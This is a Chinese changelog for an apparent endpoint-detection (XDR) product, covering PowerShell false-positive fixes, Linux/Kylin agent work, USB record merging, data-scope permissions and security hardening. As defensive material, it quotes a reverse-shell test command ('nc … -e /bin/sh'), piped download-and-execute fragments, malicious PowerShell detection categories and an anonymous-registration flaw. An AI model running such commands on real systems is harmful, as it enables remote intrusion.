1. **子串匹配**：原判定用 `"enc" in lower_script`，命中的是正常参数名
   `DnsSecIPSecEncryptionType`、`NameEncoding` —— 11/11 条都栽在这里。
2. **白名单失效**：原白名单判定附带 `len(script) < 200`，而真实脚本
   6,708~16,362 字符，白名单**从未生效过**。
3. **只认关键词不认结构**：4104 事件里最典型的良性来源是 PowerShell 模块
   自动生成的 cmdletization 样板（NetSecurity、DNS 客户端等），特征是
   `$__cmdletization` / `Microsoft.PowerShell.Cmdletization.MethodParameter`，
   单条脚本里可出现 **183 次**。这类脚本不含任何恶意意图，只是工具产物。

**新增 `agent/detector/ps_analyzer.py` 作为唯一判定入口**

- `is_generated_boilerplate()`：按结构特征识别模块生成的样板，**不是按长度**
- `detect_benign_family()`：识别 DNS / 防火墙 / GPO / WMI 等只读配置族
- `match_malicious()`：11 类真实恶意模式（下载后执行、Base64 混淆、
  `-EncodedCommand`、隐藏窗口、绕过策略、内存注入、凭据窃取、持久化、反弹连接）
- `decode_encoded_command()`：`-enc` 走 UTF-16LE base64 解码后再判定，
  避免「编码后看不出意图」漏判
- `summarize()`：提炼 cmdlets / 参数 / 路径 / URL / 风险点 / 一句话结论

**「看不懂」的两个物理原因**

- 原 `cmd` 字段只取 `details[:1000]`，而真实脚本 6.7k~16.4k 字符，
  恰好只截到无信息量的样板头部
- 原 `details` 含 **204 个字面量 `\n`、0 个真实换行**，前端渲染成一整行

现改为 `compact_evidence()` 按信息量挑行（业务动作 cmdlet 权重高于查询类与
模块声明类），并额外回填 `ScriptBlockId` / `Path` / `MessageNumber` ——
即「谁在执行、脚本来自哪个文件」。

**验证**

- 线上 11 条真实告警：**11/11 判定良性并过滤**（原来 11/11 误报）
- 4~5 个恶意样本全部上报：IEX 下载 → CRITICAL、隐藏窗口+绕过 → CRITICAL、
  计划任务持久化 → HIGH、反弹连接 → HIGH
- `-EncodedCommand` 解码后可正确识别内层意图
- 新 evidence 首行直接暴露 `Export-ModuleMember -Function 'Set-DnsClientNrptRule'`，
  一眼可辨是模块样板而不是攻击载荷

**关于「同一条告警为什么反复出现」的结论**：11 条不是重复上报，而是
**11 次真实独立事件** —— 脚本 SHA1 指纹全不同，时间跨 12-13 00:12 至
12-23 11:12，间隔 1.2~103.8 小时，`event_id` 全为 4104。终端上确实反复在跑
DNS 客户端相关配置（组策略或管理工具周期性下发），每次都是一段新的样板脚本。

## v2.18.0（2026-12-23）修复主网卡识别：探针上报 APIPA / 虚拟网卡地址

现场问题：`AGENT-FEFAE74DE21A406B` 的 `ipAddress` 上报成 `169.254.131.237`（APIPA 段）。
本机复现时旧逻辑选中的是 WSL 的 `172.31.208.1`，而系统真正的出口是 WLAN 的 `192.168.86.93`。

**根因（Python 探针 `send_heartbeat()`）**——三层缺陷叠加：

1. 枚举循环**没有 break**，`ip_addr` 被反复覆盖，**最后一块网卡胜出**。Windows 上
   VMware / Hyper-V / WSL 虚拟网卡普遍排在物理网卡之后，于是上报的是虚拟网卡地址。
2. IP 与 MAC 在**两个独立 `if`** 里赋值，最终可能一个来自 A 卡、一个来自 Z 卡，同一行数据自相矛盾。
3. **未排除 APIPA**（169.254.0.0/16）。网卡拿不到 DHCP 租约时该段不可路由，
   谁排后面就用谁，纯看枚举顺序。

**修法**：抽出 `agent/core/netinfo.py`，三层兜底，Python 与 Go 两侧同策略。

- **路由出口法**（首选）：UDP `connect()` 探测公网地址，内核只做路由查找、不发包，
  拿到系统真正会用作出口的本机地址。虚拟网卡没有默认路由，天然选不中。
- **打分枚举法**（离线时）：排除 loopback / APIPA，虚拟网卡降权（-40）、
  Down 网卡重罚（-1000）、物理网卡命名加权（+20）。
- **APIPA 兜底**：整机只有 APIPA 时**如实上报**而不是伪装成 127.0.0.1——
  前者说明链路通但没拿到租约，是有效诊断信息；后者会让人误以为探针挂了。
- MAC 一律与 IP 取自**同一块网卡**。

**权重设计上的一处修正（测试抓出）**：APIPA 惩罚必须远大于虚拟网卡降权。
初版 APIPA -50 / 虚拟 -40 过于接近，导致 `tun0`（-40）比 APIPA（-50）得分更低，
设备同时有 VPN 与一块 APIPA 网卡时会错误选 APIPA。改为 APIPA -200 / 虚拟 -40。

**服务端同步加固**：新增 `common/util/IpAddresses`，资产详情多返回 `ipProblem` 字段
（地址正常为 `null`）。APIPA 只记 WARN 并在界面提示「请检查网线与 DHCP 服务」，
**不拒收也不清空**——历史脏数据要能被看见，而不是被静默洗掉。
这样即使旧版探针继续上线，运维也能立刻识别出是哪台终端网络有问题。

**版本**：Python 探针 2.5.1 → **2.5.2**；Go 探针 3.2.0 → **3.2.1**。

**验证**：Python 16 项（含真实网卡对比）、Go 4 项（在真实 Linux 上跑交叉编译的测试二进制）、
`IpAddresses` 9 项单测、Mapper 静态守卫 68 项。真实主机检查 3/3：未报 APIPA、
与内核出口一致、IP 与 MAC 同卡。

## v2.17.1（2026-12-21）Linux / 麒麟终端系统性改造：无桌面适配 · 采集补全 · 取证语义 · 安装期登记

> 版本号说明：USB 归并的迁移脚本已占用 `sql/v2.17.0_usb_merge.sql`（随 v2.16.2 提交），
> 为避免同号两义，本轮取 `v2.17.1`。

出发点是四个必须一次性想清的问题：没有桌面系统的服务器上「弹窗」怎么办；Linux 探针的功能是否真的
都可用、数据能否采全；Linux 没有注册表，服务与 crontab 这套架构差异要不要适配；麒麟要不要单独适配。

结论是：**弹窗类处置在 Linux 上不应存在**（无桌面时弹窗只会阻塞或被丢弃），改为「能力如实声明 + 降级可观测」；
采集与取证必须按 Linux 的排查面重做，不能把 Windows 的维度照搬；麒麟必须单独识别，
因为它是本地交付的主要目标系统。

**一、命令审计改为自适应，绝不修改系统审计配置**

这是本轮唯一涉及系统层行为的决策，取向是「不越权」。

- 删除原 `ensureAuditRules()`：它会写 `/etc/audit/rules.d/60-xdr.rules` 并调 `augenrules`/`auditctl`。
  三个理由：① 客户生产机改审计配置属变更，需走审批，探针静默改等于越权；
  ② 已有审计规则的机器上再叠一条 `execve` 会放大日志量，可能打满磁盘；
  ③ 加固过的系统 auditd 处于 immutable 模式（`-e 2`），写入必然失败并留噪声日志。
- 改为 `detectAuditSupport()` **只读探测**，区分三种情况分别给出原因：
  文件不存在 / 存在但不可读（非 root）/ 存在但为空（规则未命中）。
  「不可读」不能算可用——否则前端显示「已启用命令审计」而实际一条都读不到，比明确降级更误导。
- 无 auditd 时降级为 `ScanProcOnce()`：按 `command_interval`（默认 10s）轮询 `/proc/<pid>/cmdline`。
  这是**唯一**能在无审计机器上看到「进程带了什么参数」的办法——`ps`/`netstat` 只给进程名，
  而恶意行为几乎都藏在参数里（`python -c`、`base64 -d | sh`、`curl x | bash`）。
  局限如实承认：只在进程存活期间可见，短命进程会漏，这正是降级的代价。
- 降级状态与原因随心跳上报（`commandAudit.{mode,available,degradedReason,active}`），
  并**同时**并入取证报告的 `summary.degraded`，由前端渲染成「本次排查的能力缺口」卡片。

> 端到端实测（bare alpine，无 auditd）：注入 `nc 198.51.100.9 4444 -e /bin/sh`，
> 探针 6 秒内产出 `LINUX_PROC` 来源告警，规则命中 `LINUX-REVERSE-SHELL` / CRITICAL，
> 命令行完整、pid 正确。心跳 `active` 为 `proc`，取证 `degraded` 含 `commandAudit` 原因。

**二、采集补全：把 Linux 真正该看的面补上**

- 进程 `cmdline` 补进资产上报（`runProcess`）。采集器早已读取（`collect_basic.go`），
  只是组装上报时丢弃了——属「白捡的修复」。缺了它，资产页只能看到 `/usr/bin/python3`，
  无法区分是业务脚本还是反弹 shell 载荷。截断 500 字符，避免巨型 classpath 顶大上报体积。
- 新增 Linux 专属取证维度（`forensic_linux.go`），全部并入 `persistence` 字典，
  不新增前端顶层契约：
  - `kernelModules`：解析 `/proc/modules`，用 `/lib/modules/<kernel>/modules.dep` 建已知白名单，
    不在白名单即「可能手工 insmod」；含 diamorphine/knark/adore 等 rootkit 特征。
    **这是 Windows 侧完全没有对应物的维度**：用户态工具（ps/top）看不到内核态隐藏。
  - `suidFiles`：只扫 9 个高风险目录，不做全盘 stat；判定「非可信前缀」或「属主非 root」。
  - `sudoers`：解析 `/etc/sudoers` + `/etc/sudoers.d/*`，识别 `NOPASSWD`、
    `ALL=(ALL) ALL` 等全权授权，`@includedir` 一类指令行不算生效规则。
  - `sshConfig`：五项关键配置（PermitRootLogin/PasswordAuthentication/PermitEmptyPasswords/
    PubkeyAuthentication/Protocol），**未显式声明的也列出来并说明默认值风险**。
  - `loginFailures`：扫 `auth.log`/`secure`（含轮转），按来源 IP 聚合，≥10 次才报，排除本机。
- `summary.degraded` 如实上报每项采集缺口。这是「没有异常」与「没采到」的分界线：
  两者在页面上都是空白，但对研判的意义完全相反。

**三、取证语义映射：不再把 Windows 概念按到 Linux 上**

前端此前在 Linux 报告里显示「关键自启注册表」「WMI 订阅」「PS>」——Linux 上这些概念根本不存在，
运维第一反应是「这数据是假的」。改为按 `osType` 切换口径：

- 标题与列名：`关键自启注册表 (Registry Autorun)` ↔ `开机自启服务 (systemd Units)`；
  `WMI 订阅` ↔ `开机脚本/公钥`；提示符 `PS>` ↔ `$`。
- 新增 Linux 专属「提权面与内核态排查」卡片（5 张表）。
- 命令历史兼容两种探针返回形态：Windows 回字符串数组，Linux 回 `{cmd,source,isSuspicious}` 对象。
  早期直接把对象丢进模板会渲染成 `[object Object]`。
- `persistenceList` 按平台打标签，并只把**可疑项**并入异常列表——正常项有几十条，
  全量塞进去会把真正的异常淹掉，完整清单在专属卡片里。

**四、终端登记：安装可填、事后可改、探针不覆盖人工修正**

Linux 服务器多由运维批量装机、装完即进机房，事后要求逐台登网页填单位不现实；
而单位归属直接决定数据权限（非管理员按单位过滤），缺失会让终端在非管理员的列表里「看不见」。

- `install.sh` 支持三种入口，按优先级：① 命令行静默传入（`--unit1=… --user=张三`，
  适合 Ansible/PXE 后置脚本）；② 安装期交互填写（有 TTY 且未传参时逐个询问，回车跳过）；
  ③ 服务端事后覆盖。仅在 `[ -t 0 ] && [ -t 1 ]` 时交互，避免 CI 卡死。
  用 `awk` 按 section 定位替换而非 `sed`，实测 `"网安支队 & 技术组"` 这类值不被 `&`/`|`/`\` 破坏。
- 资产详情页新增「编辑登记」表单（9 字段），保存后重新拉详情（归属影响列表与侧边栏，只改本地态会不一致）。
- **服务端双语义**（`saveAssetUser`）：
  - 探针上报 → `mergeAgentReport` **只补空字段**。否则运维在页面改完、探针一重启就写回旧值，
    现场表现是「改了没生效」，而这类问题几乎无法从日志看出原因。
  - 用户修改 → 全量覆盖 + `assertAgentVisible` 数据权限校验，防止二级单位账号把终端「搬」到自己名下。
  - `username` 是 NOT NULL 列，空值落占位串 `未登记`；其余字段 null → 空串，
    且清空必须写空串才生效（MyBatis-Plus `updateById` 默认跳过 null）。
- 网关：`/api/v1/assets/{agentId}/asset-user` **从 `agentOnly` 列表移除**。
  该路径有两个合法调用方，放在 agentOnly 里会让管理员从页面保存必然 403；
  但仍受 `agentIdMatchesPath` 约束，探针只能写自己。

**五、麒麟发行版识别加固**

麒麟官方版本号写法带 `V`（`V10`、`V10 SP1`），必须原样保留：剥成 `10` 会与内核版本混淆，
也过不了按 OS 版本分流的策略/基线匹配。多路兜底读取 `os-release` / `kylin-release` /
`neokylin-release` / `redhat-release`，覆盖银河麒麟 V10 SP1 标准镜像、V10 服务器版裸文本、
中标麒麟 NeoKylin、桌面版中文 NAME、内网非标镜像。

**验证记录**

- Go 探针 24 项测试全绿（交叉编译后在 alpine 容器执行，Windows 无法直接 `go test`）。
- 新增端到端测试 5 项：真实进程 + 真实 `/proc` + 真实 HTTP 上报，断言告警体字段
  （`rule_id`/`severity`/`mitre`/`pid`/`cmd`），并覆盖误报、去重、自进程排除、能力不谎报。
- 终端登记双语义 15 项断言全通过（首次插入 / 全量覆盖含清空 / 探针不覆盖人工值 / 探针不能写他人）。
- 网关鉴权 13 项断言全通过（反射调用真实 `JwtAuthFilter`，不复制规则）。
- 前端 `vue-tsc --noEmit` 通过；`install.sh` `bash -n` 通过。

**残留**：存量锁 2.3.x 探针没有升级模块，只能重装一次才进自升级通道；
`AGENT-FEFAE74DE21A406B` 的 IP 被上报成 APIPA `169.254.x.x`（探针取错网卡），属待修缺陷。

## v2.16.0（2026-12-17）组织级数据权限 + 告警归属补齐 + 概览改监管视角

本轮处理四件事：告警列表缺 IP/单位/责任人、登录态失效判定不生效、全平台数据要按组织层级裁剪、
概览页的「全球威胁情报态势」是装饰性假数据。前三项互相咬合（归属信息既是告警字段也是裁剪依据），
所以一并处理。**本轮改动尚未部署到线上。**

**一、告警补齐 IP / 所属单位 / 责任人**

问题表现：告警列表「受影响终端」直接展示 `AGENT-xxxx`，运维拿不到可定位地址；
「所属单位」「责任人」整列为空。

根因是三处叠加，不是单点：
1. `alert` 表根本没有 IP 字段，只有 `agent_id`；
2. `generateBaselineAlert` / `generateIntrusionAlert` / `generateRuntimeAlert` 三处
   生成告警时只写 `agent_id`，从未从资产快照回填归属；
3. 前端「所属单位」列绑定的是 `unit`，后端不存在该字段（`responsiblePerson` 绑对了，但值为空）。

修复：
- `Alert` 新增 `ipAddress`；`AlertService` 新增归属回填 `applyOwner()`，在插入告警前调用。
- 新增 `asset-service` 内部接口 `GET /api/v1/assets/internal/owner/{agentId}`，
  合成 `asset`（IP/主机名/一二级单位/责任人）与 `asset_user`（三四级单位/部门/使用人）。
- 归属缓存按结果区分 TTL：查到的归属缓 5 分钟，**查到但为空缓 30 秒**——
  归属是后补的，运维登记完希望下一条告警立刻带上单位，不能等 5 分钟；
  30 秒的折中是不让高频告警把 asset-service 打爆。另加 5 万条上限防止长期运行累积。
- 前端「受影响终端」改为主显 IP、副显主机名（无主机名时显示 agentId 后 8 位）。
- 存量回填 `sql/v2.16.0_alert_owner.sql`：加列 + 加索引 + 跨库回填，幂等可重跑，
  只补空值不覆盖人工修正过的归属。

**二、登录态失效判定与未登录访问**

- 前端路由守卫原来只判断 `localStorage` 里 token **字符串是否存在**，不看是否过期，
  所以令牌过期后仍能进入页面、直到接口 401 才被动踢出。新增 `isSessionValid()`：
  本地解 JWT payload 校验 `exp`，留 30 秒余量，过期即清会话并带 `redirect` 回登录页。
- `clearSession()` 只清 4 个登录键——原来用 `localStorage.clear()` 会连用户的界面偏好一起清掉。
- `AppLayout` 挂载时复核一次会话（守卫只在导航时跑，长时间停留在同一页时 token 可能已过期）。
- 登录页移除「演示账号: admin / admin」——线上实测该账号返 401，展示它等于误导；
  错误提示改为透出后端真实 message，不再统一盖成「请检查凭据准确性」。
- **修复一处真实认证漏洞**：`AuthService.refreshToken()` 原来不校验 tokenType，
  导致 access token 与 agent token 都能换出用户令牌。已补类型校验，
  并按「过期」与「伪造/类型不符」给出不同提示。

需澄清：nginx 对所有路由回退 `index.html`（SPA 必需），因此任何 URL 都返 200 HTML，
「不登录直接输网址能进」是观感问题；真正的拦截靠路由守卫 + 接口 401，本次两处都补上了。

**三、按组织机构裁剪数据可见范围**

规则（用户需求原文）：一级单位看全部，二级单位看本级及下级所属单位，三级单位看下级所属单位或部门。

- 新增 `common/datascope/DataScope.java`，作为全平台唯一的范围判定与 SQL 片段生成点：
  - ADMIN 不受限（平台维护者，出问题时必须能排查）；
  - 无一级单位的账号兜底为**不裁剪**——线上唯一 admin 的组织字段全是 NULL，
    若按「无组织=看不到任何数据」处理，升级后所有人打开列表都是空的，
    属比越权更严重的可用性事故；
  - 一→四级按「本级严格匹配 + 下级前缀匹配」逐级推导。
- 组织归属写入 JWT（`unit1..4` / `dept`），登录与刷新两处都写；
  网关 `JwtAuthFilter` 注入 `X-User-*` 请求头，**注入前先移除同名头**，
  防止客户端自带这些头伪造范围。
- 已接入裁剪：告警列表、告警统计（`getStats` 原本是全表 `selectCount(null)`）、
  告警按单位排名、资产列表、资产导出、资产详情（越权按「资产不存在」处理，不暴露 id 是否有效）。

**本轮修掉的一个关键缺陷（会造成「三级单位看到空列表」）**：
`unit_level3/4` 在 `asset` 表里根本不存在，只存在于 `asset_user`（使用人登记）。
即「终端已上线但还没登记使用人」时这两列天然为 NULL，若写成严格 `unit_level3 = ?`，
这些终端会从三级/四级用户视野里彻底消失——数据没丢，但完全没法用。
已改为 `(unit_level3 = ? OR unit_level3 IS NULL OR unit_level3 = '' OR unit_level3 = '-')`，
一级、二级仍严格匹配，不跨单位。代价是三级用户会多看到本二级单位内归属未登记的记录，
这些恰恰是最需要有人管的；取舍是把「无终端落在视野盲区」优先于「更细的隔离」。

**为什么还要容忍 `'-'`**：线上实测发现历史数据把空层级写成了 `-` 字面量
（6 条 `asset_user` 里 5 条 `unit_level4 = '-'`，1 条 `unit_level3 = '-'`），
且全部出现在末级未填的位置、没有任何一条把 `-` 当真实单位名。
若不兼容，四级单位用户会被这个占位符挡掉全部记录。
选择在查询侧兼容而不是批量刷数据——改数据会影响其他未知消费方，查询侧兼容无副作用。

**部署前复查发现并修掉的第二个缺陷（会导致线上 500）**：
告警统计的三个 Mapper 方法用 `${scopeCond}` 做**文本拼接**，而 `DataScope.sqlCondition()`
产出的是 JDBC 位置占位符 `?`。`?` 不是 MyBatis 参数，执行时会抛
"Parameter index out of range" 或参数未设置；已在真实 MySQL 上复现为语法错误
`ERROR 1064 ... near '? AND unit_level2 = ?'`。
修复方式是新增 `sqlConditionNamed()`，产出 `#{u1}..#{u4}` 命名占位符专供 `${}` 路径，
`sqlCondition()` 的 `?` 版本继续供 MyBatis-Plus `apply(cond, args)` 使用。
两套片段语义必须完全一致，已加回归测试断言列序列相同、且互不残留对方占位符。

**越权防护的 fail-closed 处理**：`scopeWrapper()` 里若发现条件中 `?` 的个数与
参数个数不一致，抛异常拒绝查询——**不能**退化为"跳过过滤继续查"，
那等于不加任何限制、让用户看到全部数据，是比报错严重得多的越权。

**四、安全概览改为监管视角**

- 「全球威胁情报态势」（一张没有真实数据的装饰图）替换为**单位风险排名**：
  按一级单位聚合告警，横轴拆成「高危及以上 / 其他告警」堆叠条形，
  让监管者一眼看出哪个单位问题最严重，而不只是知道总共有多少条。
- 同一张卡片里硬编码的 `94%` 合规健康度属同一类假数据，一并接上管理视图同源统计
  （`getManageBoard().compliance`）：无数据时显示 `—` 并给出原因，不再编造数字。
  这里刻意用 `null` 而非 `0` 表示空态——`0%` 是「检查了但全不合格」需要立刻处置，
  与「还没跑检查」混同会让值班人员误判。
- 达标率配色按处置语义分档（≥90 健康 / 70–89 预警 / <70 风险），与合规页口径一致。

**五、验证**

- `vue-tsc --noEmit` 通过；`npm run build` 通过；产物已确认含 board 分包、无「全球威胁情报态势」残留。
- 后端 `mvn package`：common / threat / asset / auth / api-gateway 五模块 BUILD SUCCESS。
- 新增 `scripts/datascope_sql_test.py`：用 sqlite 内存库**真实执行**裁剪 SQL，
  验证 6 种角色形态的可见集合 + 跨单位越权 + 视野盲区，12 项全通过。
  仅做字符串与参数个数比对证明不了语义——过松是越权、过严是空列表，两种错在字符串层面都看不出来。
- `scripts/datascope_test.py`（14 项）、`scripts/auth_session_test.py`（12 项）同步更新后全部通过。

**六、遗留**

- 真实环境 e2e（登录 → 单位账号 → 验证只见本单位数据）未做：本机 Docker 未运行，
  无法起 MySQL/Redis。已用 sqlite 等价验证覆盖 SQL 语义部分，接口层串联待部署后实测。
  （→ 已于 v2.16.1 部署时在线上补齐，见下文 v2.16.1「六、验证」。）
- `sql/v2.16.0_alert_owner.sql` 尚未在任何环境执行。（→ 已于 2026-12-20 在线上执行，
  71 条告警的 IP/单位/责任人全部回填。）

## v2.16.2（2026-12-21）USB 按设备归并 + 流量抓包修复 + 明细查询与流量清理

本轮处理三件事：外设记录「一块盘反复上报几百行」、Win10 探针抓不到流量、七张明细表缺少查询入口。
用户对 USB 的决策是**保留插拔次数**、按设备归并，页面只展示首次插入 / 最后插入 / 使用次数，
其余信息收进详情；TRAFFIC 改为按 `last_updated` 清理、DNS 暂不清理；查询上限接受「只查最近 2,000 条」。

**一、USB 外设记录按设备归并（核心）**

问题表现：同一块 U 盘在列表里出现几百行，`status` 全是 HISTORY；页面上还有大量
「可扩展主机控制器」「USB 根集线器」等根本不是外设的条目。

根因分三层，只修一层不够：

1. **服务端指纹把 `lastSeen` 时间戳拼了进去**。探针每轮采集都会刷新 `lastSeen`，
   指纹随之变化，`upsertAsset` 回查永远查不到上一行 → 每轮 INSERT 新行。
   实测线上 `AGENT-85CE3753` 11 个设备累计 2,805 行（255 倍）、`AGENT-5D0068E6` 922 行、
   `AGENT-B763DD49` 471 行，全库 4,740 行实际只对应约 50 台设备。
2. **探针侧没有存储类过滤**。PCI 总线上的 USB 主机控制器、根集线器、复合设备全被当作外设上报。
   实测 4,168 条 `class=USB` 记录里 3,719 条（89%）是噪声，中文系统尤其严重 ——
   原过滤只匹配英文 `Host Controller`，而中文系统报的是「可扩展主机控制器」，完全匹配不上。
3. **`incremental_manager.get_diff()` 遍历所有字段比对**，`lastSeen` 每轮都变 → 每轮判 `UPDATE` 必报，
   即使服务端指纹修好了，探针仍会持续推送同一条。

修复（端、云各半，缺一不可）：
- 服务端 `buildFingerprint` 的 USB 分支改为**纯 `deviceId`**；缺 `deviceId` 时降级用
  `noDevId:name|class` 而不是空串（空串会让该终端所有外设归并成一条）。
- 新增 `nextInsertCount()`：只有「上次非 CONNECTED → 本次 CONNECTED」才把 `insertCount` 加一，
  拔出时不清零。插拔次数只能靠这个计数体现，归并后不再靠行数堆。
- 探针 `_is_storage_usb()` 四关判定：①`deviceId` 必须是 USB 总线前缀（排内置 SCSI/NVMe 盘）
  ②名称黑名单排集线器/主机控制器/复合设备/**SES 附属接口**（中英双语）
  ③`USBSTOR\` 下只放行 `Disk&` / `CdRom&`（`Other&` 是同一块盘的 SES 附属接口，会重复）
  ④`USB\` 前缀要求 `class ∈ {diskdrive, cdrom, usbstor}`。
- 探针 `incremental_manager` 新增 `_VOLATILE_FIELDS = {cpuPercent, memoryPercent, lastSeen, timestamp}`，
  这些字段变化不再触发上报。
- **服务端补一层兜底过滤** `filterUsbNoise()`：线上仍有大量 2.3.x/2.4.x 存量探针不会自动升级，
  只靠探针过滤的话，迁移脚本刚清干净的噪声会随这些终端下次上报重新长回来，
  且表现为「上线当时正常、几天后又出现」，很难归因。放在落库前拦截是唯一稳定位置。

页面（`AssetDetailView`）：外设表列改为 **设备名称 / 首次插入 / 最后插入 / 使用次数 / 当前状态 / 操作**，
硬件 ID、盘符、原始 JSON 移入「详情」抽屉；七张明细表统一加搜索框（分表存关键词，不共用）。

存量数据迁移 `sql/v2.17.0_usb_merge.sql`：备份 → 删噪声 → 按 `deviceId` 归并（保留 `last_updated` 最大行，
`insertCount` = 原行数）→ 指纹改写为纯 `deviceId` → 核对。本地实测 2,664 → 770 行、35 台设备、噪声归零。

**二、Win10 探针抓不到流量**

根因是 `scapy.sniff(iface=None)` 在多网卡机器上选到了 Loopback / Hyper-V 虚拟网卡，
**不报错、永远 0 个包**，属于最难定位的一类问题。另外老实现里抓包线程异常即退出，
之后永久不再抓包，而健康度仍报 `empty`（reason 为空串「确实没流量」与「线程死了」无法区分）。

修复：新增 `_pick_physical_iface()`，排 Loopback/Hyper-V/VPN/APIPA，按「是否有默认网关」（+10）
与私网地址（+1）打分取最高；抓包线程改为循环，异常后 30 秒重试并**重新选网卡**；
`collect()` 增加 `snifferAlive` / `snifferError` / `snifferIface` / `packetsSeen` 四个可观测字段；
`_summarize_collector` 对 TRAFFIC 单独判三态：线程死 → `failed` 带原因、活着无包 → `empty`
带网卡与累计收包数、有包 → `ok`。实测 20 秒抓到 876 报文 / 46 会话 / 6 条 DNS，
正确选中 `192.168.86.93`（排除了 `172.31.208.1`、`192.168.11.1`、APIPA 与 Loopback）。

**三、查询上限与流量清理**

- `TRAFFIC_MAX_ITEMS` 300 → 2000（与查询侧上限对齐，否则探针多采的部分会被静默丢弃）；
  写入走批量 `INSERT IGNORE`，实测 2000 条约 300ms，不影响探针 15s 预算。
- 时间范围查询 `LIMIT 1000` → `2000`：实测 2000 行约 1.5MB / 0.9s 仍可用，
  再翻倍到 3MB 前端表格开始明显掉帧。
- 保留期清理判据改为 `last_updated`（原为 `first_seen`，会把「上周建立、今天仍在通信」的长连接
  误判为过期数据删掉）；**只清 TRAFFIC，DNS 按决策保留** —— DNS 数据量小（去重后几十到几百条），
  却是「某台机器长期解析过哪些域名」回溯分析的唯一来源，滚掉就查不回来。

**验证**

- Java 真码（反射调真实私有方法）：`UsbInsertCountCheck` 8/8、`UsbFingerprintCheck` 8/8、
  `UsbServerFilterCheck` 14/14。
- 探针侧 `_is_storage_usb` 6/6，与服务端 `keepUsb` 判定口径逐项对齐。
- 服务端端到端：模拟旧探针上报 5 条混合数据（含 SES / Generic USB Hub / 中文主机控制器），
  落库仅 2 条存储设备，日志 `收到=5 保留=2 丢弃=3`。
- UI 端到端（`scripts/usb_ui_test.py`）21/21：五列表头正确、硬件 ID 已移出主表、
  搜索「无命中清空 / 有命中过滤 / 清空恢复」、详情抽屉含硬件 ID 与插入时间、
  其余六表搜索框全部存在。桌面 1440×900 下布局正常。
- `scripts/mapper_guard_test.py` 68/68。

**已知限制**

- 存量探针 2.3.x **没有升级模块**，USB/流量修复只能重装一次才进自升级通道。
- 迁移脚本需在部署时执行；已建备份表 `host_asset_record_usb_bak_v2170` 可还原。

## v2.16.1（2026-12-19）安全加固：注册凭证 · 传输加密 · 越权收口 · 超时补齐

本轮不是功能迭代，是对竞品对比中查出的**五个 P0 级缺陷**的集中修复。
其中三个属于「已上线且可被直接利用」：注册接口可匿名写入、数据全链路明文、
按 id 直取接口无归属校验。

> **v2.16.0 与 v2.16.1 已于 2026-12-20 合并部署到线上（111.229.201.185），
> 线上由 v2.13.1 直接跨到 v2.16.1。** 七个 jar 同批全换 + 前端 + compose，
> 并按方案 A（`XDR_ENROLL_SECRET` 留空、`XDR_ALLOW_UNAUTH_REGISTER=true`）保持
> 与升级前一致的注册行为。部署后完成 7 项接口级越权验证，全部通过。

**一、探针注册凭证（唯一匿名可写入口）**

原实现：`/api/v1/auth/agent/register` 在网关白名单中（探针首次运行无令牌，必须放行），
`registerAgent()` 只校验 agentId 的格式正则，随后直接签发 30 天 AGENT 令牌。
任何人提交 `{"agentId":"AGENT-DEADBEEF1234"}` 即可获得合法身份。

真正的风险不是读走数据，而是**写数据投毒**：伪造高危告警可淹没真实告警、
占满处置队列；伪造资产记录会污染监管报表。对一个以合规交付物为卖点的系统，
被污染的数字比没有数字更危险。

修复：
- 新增 `AgentEnrollAuthenticator`，校验请求头 `X-Enroll-Secret`，
  用 `MessageDigest.isEqual` 做**常量时间比较**（普通 equals 会在首个不同字节提前返回，
  可被逐字节猜密钥）。
- **fail-closed 三态**：已配置密钥 → 强制校验；未配置且显式打开
  `allow-unauthenticated-register` → 放行并打 WARN（仅自测）；未配置且未放行 → **拒绝注册**。
  默认走第三条：宁可让运维在部署时被明确挡住去配密钥，也不要默认开着后门等人发现。
- 错误信息区分运维错误与攻击行为：服务端完全未配密钥时返回 503 并提示如何修复；
  密钥错误返回 401。两者都不回显期望值。
- 探针侧（Windows Python + Linux/Go 双端）携带凭证，并区分 401/403/503 给出
  可操作的排障提示——这是部署阶段最常见的阻塞点，日志含糊会直接导致现场反复试错。
- 凭证支持环境变量 `XDR_ENROLL_SECRET` 注入，**优先于配置文件**：
  配置包常在多台机器间复制，密钥不该写进包里。
- compose 用 `${XDR_ENROLL_SECRET:?...}` 强制要求：未设置则 `docker-compose up` 直接报错，
  不会启动一个"看起来在跑但探针全都注册不上"的实例。

**残留风险（如实记录）**：这是共享密钥模型，持有密钥的主机仍可冒充任意 agentId 覆盖他人数据。
彻底解决需要「每台终端一个一次性引导令牌」（管理端生成、限次数、绑定主机指纹），
那需要一套终端分发流程，不在本轮范围。当前把攻击面从"任何人"缩小到"拿到配置包的人"。

**二、传输加密（探针 + 前端全链路）**

原状态：`nginx.conf` 只有 `listen 80`，探针默认 `http://`，`comm_manager.py`
全文件**没有任何 `verify=`**（requests 默认校验但对自签证书会失败且无法配置 CA）。

修复：
- 探针新增 `agent.verify_tls`（默认 true）与 `agent.ca_bundle`（自签场景指向内网 CA）。
  `verify` 落在 **Session 级**而不是逐次请求：所有上报、轮询、升级包下载复用同一 Session，
  任何一处漏传都会变成"偶尔校验、偶尔不校验"，比统一不校验更难审计。
- 相对路径的 CA 按**程序安装目录**解析，不用工作目录——计划任务启动时工作目录是
  `C:\Windows\System32`，用工作目录会出现"手工跑能通、装成服务就不通"。
- Go 探针同样配置到 `Transport.TLSClientConfig`，并显式 `MinVersion: TLS1.2`。
- 启动时把传输层状态一次性说清楚：明文 HTTP、关闭校验、CA 路径不存在、
  缺注册凭证，四种情况分别给出对应告警，避免现场靠猜。
- 新增 `deploy/frontend/nginx-tls.conf.template` 与自签证书生成脚本，
  部署说明见 `docs/upgrade_2026-12-19_v2.16.1_部署步骤.md`。

**三、越权收口（本轮最实质的修复）**

查出三类越权，其中第一类影响面最大：

1. **服务间调用丢失身份头**（影响所有跨服务数据）：
   `DataScope.current()` 依赖网关注入的 `X-User-*`，但 RestTemplate 互调不经网关，
   头不会自动带过去，取不到请求上下文时返回 `unrestricted()` 兜底。
   后果：三级单位用户 → 网关（注入头）→ asset-service（正确裁剪），
   同一请求到 threat-service 却**拿到全网数据**。页面主体是对的，聚合数字悄悄扩大——
   这种越权最难被发现，因为用户不报错。
   → 新增 `DataScopeHeaderInterceptor`（放 common），四个服务的 RestTemplate 全部注册。
   只传身份头、**不复制 `Authorization`**：下游没有验签密钥与黑名单，复制过去只是摆设。
   无上下文时不注入任何头，保留 `unrestricted` 兜底给探针上报/定时任务用。

2. **按 agentId / alertId 直取无归属校验**（涉及 8 个资产接口 + 3 个告警接口 +
   13 个基线接口 + 1 个合规接口）：
   列表已裁剪，但 `/assets/{agentId}/summary|events|traffic-peers|details|timeline|
